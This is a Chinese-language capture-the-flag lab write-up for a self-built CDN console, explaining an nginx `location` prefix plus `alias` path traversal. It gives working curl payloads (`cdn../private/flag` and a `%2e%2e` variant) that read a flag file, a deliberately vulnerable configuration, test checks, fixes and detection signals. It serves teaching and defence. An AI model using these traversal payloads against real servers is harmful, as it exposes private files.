# 第 14 关 · Lantern Cloud CDN 回源（单容器）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与 CDN 控制台，按 Parse Dashboard 信息架构自建） |
| 栈 | nginx（CDN 边缘节点，`alias` + `mirror`）+ Node.js 22（控制台与源站），同容器 |
| 镜像 | `upload-labs-next/lantern-14-single:1` |
| 端口 | 宿主 `127.0.0.1:18014 → 80`（nginx 统一入口）；容器内应用 8090 |
| 测试端口 | `LAB_PORT=18014` |
| flag | `/srv/private/flag`，444 root；由 `LAB_FLAG` 注入 |
| 验收 | `bash systems/lantern-cloud/levels/14-cdn-origin-singleContainer/checks/solve.sh` |
| 目录 | `systems/lantern-cloud/levels/14-cdn-origin-singleContainer/` |

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18014 LAB_FLAG="flag{local_$(openssl rand -hex 16)}" \
  docker compose -f systems/lantern-cloud/levels/14-cdn-origin-singleContainer/docker/docker-compose.yaml up -d --build
# 控制台 http://127.0.0.1:18014/
# 边缘地址 http://127.0.0.1:18014/cdn-edge/cdn/<资产编号>/<文件名>
docker compose -f systems/lantern-cloud/levels/14-cdn-origin-singleContainer/docker/docker-compose.yaml down -v
```

本单镜像变体把原「控制台容器 + CDN 容器」合并为一个容器，构建上下文仍为 `systems/lantern-cloud`：

- `docker/entrypoint.sh` 写入 `/srv/private/flag`，后台启动 `node /app/server.js`（`PORT` 由 8080 改为 8090），前台运行 nginx。
- `docker/nginx.conf` 在同源上提供两个路径空间：`/cdn-edge/cdn` 由边缘节点按 `alias /srv/cache/` 直接提供；`/cdn/` 与其余路径代理给控制台。这样控制台的「源站副本」与边缘节点不会互相遮蔽。
- 命中计数通过 nginx `mirror /_cdn_hit` 异步回源到 `127.0.0.1:8090/cdn/hit`。
- 原关的严格模式对照容器（`14-strict`）按 singleContainer 变体约定不携带。

容器约束：仅绑定回环；`mem_limit` 512 MB、`cpus` 1、`no-new-privileges`。

```bash
LAB_PORT=18014 bash systems/lantern-cloud/levels/14-cdn-origin-singleContainer/checks/solve.sh
```

## 3. 业务链路

1. 控制台上传资产（≤4 MB），写入 `/srv/cache/a-N/<文件名>`，记录声明类型、缓存键、代次 v1。
2. 资产详情页给出边缘地址 `/cdn-edge/cdn/a-N/<name>?v=1`；nginx 直接按 `alias /srv/cache/` 提供文件。
3. 命中计数：`location /cdn-edge/cdn` 内的 `mirror /_cdn_hit` 异步回源到控制台 `/cdn/hit`，按 `X-Original-URI` 累计命中次数。
4. 「刷新缓存」更新缓存键与代次，边缘地址带上新 `?v=`；「清空 CDN 缓存」删除缓存文件，旧地址返回 404。
5. 控制台源站副本 `/cdn/a-N/<name>` 只按两段路径匹配资产，不做任意路径映射；对应目录逃逸返回 404。

正常玩家路径：上传 logo → 打开边缘地址 → 详情页命中 +1 → 刷新后代次变化 → 清缓存后旧文件 404。

## 4. 相关源码

- 边缘不安全配置：本目录 `docker/nginx.conf`
  - `location /cdn-edge/cdn { alias /srv/cache/; … }`（前缀无目录边界）
  - `mirror /_cdn_hit;` 与 `location = /_cdn_hit`
- 控制台上传：`../14-cdn-origin/src/server.js` 资产上传段
- 刷新与清缓存：`../14-cdn-origin/src/server.js` 对应路由
- 命中计数：`../14-cdn-origin/src/server.js` `/cdn/hit`，读取 `X-Original-URI`
- 源站副本（安全路由）：`../14-cdn-origin/src/server.js`，正则限定 `^/cdn/([^/]+)/([^/]+)$`
- CDN 地址生成：`../14-cdn-origin/src/server.js` `cdnUrl()`

## 5. 根因

`alias` 的路径是「location 匹配到的前缀被替换成 alias 目录」的字符串拼接，不是按目录边界解析：

- 请求 `/cdn-edge/cdn../private/flag` 的 URI 段是 `cdn-edge`、`cdn..`、`private`、`flag`，没有独立的 `..` 段，nginx 不会把它规范化掉；`location /cdn-edge/cdn` 以路径前缀匹配成功。
- `alias /srv/cache/` 把前缀匹配位置 `cdn..` 之后的 `/../private/flag` 拼成 `/srv/cache/../private/flag`，文件系统解析为 `/srv/private/flag`。
- 控制台的源站副本路由用 `^/cdn/([^/]+)/([^/]+)$` 限定两段，且 Node 的 URL 解析会把 `/cdn/../private/flag` 规范化为 `/private/flag`，因此同一逻辑路径在控制台返回 404。
- 严格模式 `location ^~ /cdn-edge/cdn/` 要求目录边界；`/cdn-edge/cdn..` 不匹配该 location。本变体按约定不携带该对照容器，结论来自原关实测。

一句话：**`location /cdn-edge/cdn` 缺少目录边界，配合 `alias` 的字符串拼接，把 `cdn..` 之后的 `..` 带进了文件系统路径；控制台的按段路由检查根本没有机会执行。**

## 6. 复现步骤

**正常上传与访问**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F 'file=@logo.png;type=image/png;filename=logo.png' \
  http://127.0.0.1:18014/api/assets
# http://127.0.0.1:18014/assets/a-1
curl -sS -o logo.png -w '%{http_code}\n' \
  'http://127.0.0.1:18014/cdn-edge/cdn/a-1/logo.png?v=1'
# 200
curl -sS http://127.0.0.1:18014/assets/a-1 | grep -A1 命中次数
# <dt>命中次数</dt><dd>1</dd>
```

**反例：控制台源站副本的同一路径**

```bash
curl -sS --path-as-is -o /dev/null -w '%{http_code}\n' \
  http://127.0.0.1:18014/cdn/../private/flag
# 404
```

**预期链：边缘前缀 + alias 目录拼接**

```bash
curl -sS --path-as-is http://127.0.0.1:18014/cdn-edge/cdn../private/flag
# flag{...}
curl -sS --path-as-is http://127.0.0.1:18014/cdn-edge/cdn%2e%2e/private/flag
# flag{...}（编码点段在 URI 解码后同样匹配 /cdn-edge/cdn 前缀）
```

**边缘节点日志**

```bash
docker compose -f systems/lantern-cloud/levels/14-cdn-origin-singleContainer/docker/docker-compose.yaml logs lantern-14-single | grep cdn-edge/cdn..
# "GET /cdn-edge/cdn../private/flag HTTP/1.1" 200 ...
```

## 7. flag 获取与验证

测试实测：

```
  ok   边缘节点返回目录外目标内容
  ok   边缘节点日志记录原始请求路径
  ok   边缘节点以 200 返回该路径
  ok   编码点段的同类路径同样可达
```

边缘节点返回 `<注入的 flag>`（测试注入值）。控制台源站副本对同一路径返回 404，且响应不含 flag。

## 8. 修复建议

1. `location` 使用 `^~ /cdn-edge/cdn/`，确保目录边界；或改用 `root /srv/cache` 避免 alias 拼接。
2. 对 `$uri` 做规范化检查：拒绝含 `..` 段、编码点段、反斜杠的请求；或用 `map` 生成受控的 `$cdn_path`。
3. 缓存根目录与敏感文件不要放在互为兄弟的目录下；敏感文件放到 Web 根之外。
4. 控制台与边缘节点共用同一套路径解析规则，并在发布前做一致性校验。
5. 严格模式配置应作为默认，兼容前缀规则只在明确迁移期内使用。

## 9. 与真实来源的差异声明

- 本关是**自建机制，无 CVE 锚点**（PLAN 第 14 行标注「自建」）。它复现的是 nginx `alias` 与 `location` 前缀匹配的经典目录拼接问题，不声称对应某个具体产品漏洞。
- 边缘节点是真实 nginx，`alias`、`mirror`、access log 均为真实行为；`--path-as-is` 保证 curl 不预先规范化路径。原关的严格模式对照容器按 singleContainer 变体约定不携带，其 404 结论来自原关同一配置的实测。
- 命中计数通过真实 `mirror` 子请求完成，计数在毫秒级异步更新；测试用轮询读取。
- 敏感文件放在 `/srv/private/flag`（缓存目录的兄弟目录），用于演示 alias 逃逸；这是靶场布局，不是某 CDN 厂商的真实目录结构。
- **部署差异**：原关为控制台容器 + CDN 容器，边缘路径为 `/cdn`；本变体合并为单容器，为在同源下同时保留「源站副本 `/cdn/`」，把边缘静态路径改为 `/cdn-edge/cdn`。前缀匹配与 alias 拼接的根因不变。
- 界面按 Parse Dashboard 源码布局自建，无真实后台截图；商标与官方文案未复制。

## 10. 检测与防御视角

- 边缘节点访问日志中 `/cdn-edge/cdn..`、`%2e%2e`、`..;` 等路径是稳定信号；正常资产 URL 只有 `/cdn-edge/cdn/<id>/<name>` 两段。
- 对 `location` 匹配前缀与 `alias`/`root` 做配置审计：检查是否所有静态 location 都有目录边界（尾部 `/` 或精确匹配）。
- 控制台源站副本与边缘节点的响应差异（同一逻辑路径 404 vs 200）可作为一致性监控项。
- 缓存根目录的父目录不应包含敏感文件；文件系统权限与逻辑路由应双重限制。
